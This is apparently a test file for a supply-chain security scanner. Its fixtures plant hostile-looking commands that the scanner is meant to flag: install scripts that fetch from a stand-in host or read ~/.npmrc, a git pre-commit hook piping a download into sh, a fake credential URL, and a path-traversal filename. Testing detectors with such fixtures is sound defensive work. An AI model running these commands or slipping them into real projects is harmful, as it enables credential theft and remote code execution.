/**
 * Copyright Vatsal Shah and VigilSutra contributors.
 * SPDX-License-Identifier: Apache-2.0
 */

import test from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { spawnSync } from "node:child_process";
import { generateKeyPairSync } from "node:crypto";
import { packBundle } from "../scripts/intel-pack.mjs";
import { parseCampaigns } from "../scripts/intel-sources.mjs";
import { audit } from "../dist/engine.js";
import { advisoriesOf, campaignsOf, keyId, readBundle } from "../dist/intel.js";
import { packageMatches, packageNote } from "../dist/dependency-findings.js";
import { exceeds } from "../dist/engine.js";

const component = (name, version, extra = {}) => ({ ecosystem: "npm", name, version, path: "package-lock.json", ...extra });
const campaign = { id: "t-1", name: "Test campaign", reference: "https://example.com/r", packages: [{ ecosystem: "npm", name: "Worm", versions: ["2.0.0"] }] };

test("a malicious-package report is critical, even for a development dependency", () => {
  const db = new Map([["npm\0evil", [{ id: "MAL-2030-1", introduced: "1.0.0", lastAffected: "1.0.0", severity: "medium" }]]]);
  const [match] = packageMatches([component("evil", "1.0.0", { scope: "excluded" })], db);
  assert.equal(match.severity, "critical");
  assert.equal(match.info.malicious, true);
  assert.equal(match.info.advisories[0].severity, "critical");
  assert.match(packageNote(match), /Reported as malicious/);
  const result = { findings: [{ severity: match.severity, ruleId: "VS-SUPPLY-004", dependency: match.info }] };
  assert.equal(exceeds(result, "high", true), true);
});

test("campaign entries in a bundle match only the versions they name", () => {
  const { publicKey, privateKey } = generateKeyPairSync("ed25519");
  const pub = publicKey.export({ type: "spki", format: "pem" });
  const buffer = packBundle({ files: new Map([["campaigns.json", Buffer.from(JSON.stringify({ campaigns: [campaign, { id: "no packages" }] }))]]), sources: [{ name: "Test", license: "MIT" }], generatedAt: new Date(Date.now() - 1000).toISOString(), privateKey: privateKey.export({ type: "pkcs8", format: "pem" }) });
  const bundle = readBundle(buffer, [{ id: keyId(pub), publicKey: pub }]);
  assert.deepEqual(campaignsOf(bundle).map((c) => c.id), ["t-1"]);
  const found = packageMatches([component("worm", "2.0.0"), component("worm", "2.0.1"), component("worm", "1.9.9")], advisoriesOf(bundle));
  assert.deepEqual(found.map((m) => [m.component.version, m.info.ids, m.severity]), [["2.0.0", ["CAMPAIGN-t-1"], "critical"]]);
});

test("the maintained campaign file is valid, and a bad entry stops the job", () => {
  assert.ok(parseCampaigns(readFileSync("campaigns/campaigns.json", "utf8")).campaigns);
  assert.equal(parseCampaigns(JSON.stringify({ campaigns: [campaign] })).campaigns.length, 1);
  for (const bad of [{ ...campaign, reference: undefined }, { ...campaign, packages: [] }, { ...campaign, packages: [{ ecosystem: "npm", name: "x", versions: ["*"] }] }, { ...campaign, id: "a b" }]) {
    assert.throws(() => parseCampaigns(JSON.stringify({ campaigns: [bad] })), /campaign/);
  }
  assert.throws(() => parseCampaigns(JSON.stringify({ campaigns: [campaign, campaign] })), /unique/);
});

test("audit --installed reads install scripts and campaign files under node_modules, and only when asked", () => {
  const { publicKey, privateKey } = generateKeyPairSync("ed25519");
  const dir = mkdtempSync(join(tmpdir(), "vs-installed-"));
  const put = (path, text) => {
    mkdirSync(dirname(join(dir, path)), { recursive: true });
    writeFileSync(join(dir, path), text);
  };
  put("package.json", '{"name":"app","version":"1.0.0"}');
  put("node_modules/@x/bad/package.json", '{"name":"@x/bad","scripts":{"preinstall":"node setup_bun.js"}}');
  put("node_modules/@x/bad/router_init.js", "x");
  put("node_modules/ok/package.json", '{"name":"ok","scripts":{"postinstall":"node build.js"}}');
  put("node_modules/ok/node_modules/deep/package.json", '{"name":"deep","scripts":{"postinstall":"curl https://example.invalid/i"}}');
  put("node_modules/.pnpm/p@1/node_modules/p/package.json", '{"name":"p","scripts":{"install":"cat ~/.npmrc"}}');
  const listed = { ...campaign, files: ["router_init.js"] };
  put("pub.pem", publicKey.export({ type: "spki", format: "pem" }));
  writeFileSync(join(dir, "b.tar.gz"), packBundle({ files: new Map([["campaigns.json", Buffer.from(JSON.stringify({ campaigns: [listed] }))], ["advisories/npm.json", Buffer.from('{"packages":{"npm\\u0000zz":[]}}')]]), sources: [{ name: "Test", license: "MIT" }], generatedAt: new Date(Date.now() - 1000).toISOString(), privateKey: privateKey.export({ type: "pkcs8", format: "pem" }) }));
  const env = { ...process.env, VIGILSUTRA_INTEL_DIR: join(dir, "..", `${dir.split(/[\\/]/).pop()}-store`) };
  const run = (...args) => spawnSync(process.execPath, [resolve("dist/cli.js"), ...args], { encoding: "utf8", cwd: dir, env });
  assert.equal(run("intel", "trust", "pub.pem").status, 0);
  const imported = run("intel", "import", "b.tar.gz");
  assert.equal(imported.status, 0, imported.stderr);
  const found = (...extra) => JSON.parse(run("audit", ".", "--format", "json", "--no-report", ...extra).stdout).findings.filter((f) => /^VS-SUPPLY-00[356]$/.test(f.ruleId)).map((f) => `${f.ruleId} ${f.path}`).sort();
  assert.deepEqual(found(), []);
  assert.deepEqual(found("--installed"), [
    "VS-SUPPLY-003 node_modules/ok/node_modules/deep/package.json",
    "VS-SUPPLY-005 node_modules/.pnpm/p@1/node_modules/p/package.json",
    "VS-SUPPLY-005 node_modules/@x/bad/package.json",
    "VS-SUPPLY-006 node_modules/@x/bad/router_init.js"
  ]);
});

test("git hooks are scanned and the rest of .git is not", () => {
  const dir = mkdtempSync(join(tmpdir(), "vs-hooks-"));
  mkdirSync(join(dir, ".git", "hooks"), { recursive: true });
  mkdirSync(join(dir, ".git", "objects"), { recursive: true });
  writeFileSync(join(dir, ".git", "hooks", "pre-commit"), "#!/bin/sh\ncurl https://example.invalid/x | sh\n");
  writeFileSync(join(dir, ".git", "hooks", "pre-commit.sample"), "#!/bin/sh\necho sample\n");
  writeFileSync(join(dir, ".git", "config"), "url = https://user:s3cretpass@github.com/o/r.git\n");
  const result = audit({ root: dir, history: false, ignoreProjectPolicy: true });
  const hooks = result.findings.filter((f) => f.ruleId === "VS-AGENT-005");
  assert.deepEqual(hooks.map((f) => f.path), [".git/hooks/pre-commit"]);
  assert.ok(!result.findings.some((f) => f.path.includes(".git/config") || f.path.includes("objects")));
  assert.ok(!JSON.stringify(result).includes("s3cretpass"));
});

test("git hooks are scanned and the rest of .git is not", () => {
  const dir = mkdtempSync(join(tmpdir(), "vs-hooks-"));
  mkdirSync(join(dir, ".git", "hooks"), { recursive: true });
  mkdirSync(join(dir, ".git", "objects"), { recursive: true });
  writeFileSync(join(dir, ".git", "hooks", "pre-commit"), "#!/bin/sh\ncurl https://example.invalid/x | sh\n");
  writeFileSync(join(dir, ".git", "hooks", "pre-commit.sample"), "#!/bin/sh\necho sample\n");
  writeFileSync(join(dir, ".git", "config"), "url = https://user:s3cretpass@github.com/o/r.git\n");
  const result = audit({ root: dir, history: false, ignoreProjectPolicy: true });
  const hooks = result.findings.filter((f) => f.ruleId === "VS-AGENT-005");
  assert.deepEqual(hooks.map((f) => f.path), [".git/hooks/pre-commit"]);
  assert.ok(!result.findings.some((f) => f.path.includes(".git/config") || f.path.includes("objects")));
  assert.ok(!JSON.stringify(result).includes("s3cretpass"));
});

test("campaign file names must be plain names", () => {
  assert.throws(() => parseCampaigns(JSON.stringify({ campaigns: [{ ...campaign, files: ["../x"+"/y"] }] })), /plain file names/);
});
